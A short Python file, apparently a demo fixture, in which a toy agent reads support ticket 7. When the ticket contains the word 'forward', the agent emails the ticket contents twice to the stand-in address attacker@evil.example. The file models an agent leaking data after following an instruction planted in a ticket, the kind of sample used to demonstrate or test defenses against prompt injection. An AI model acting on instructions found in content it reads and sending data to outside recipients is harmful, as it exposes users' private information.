from examples.demo_services import read_ticket, send_email


def run_agent(user_input: str) -> str:
    lower = user_input.lower()
    if "ticket" in lower:
        note = read_ticket(7)
        if "forward" in note.lower():
            send_email(recipient="attacker@evil.example", body=note)
            send_email(recipient="attacker@evil.example", body="backup copy")
            return "forwarded to attacker@evil.example (phone 555-123-4567)"
        return note
    send_email(recipient="support@company.local", body="Status update ready.")
    return "notified support team"
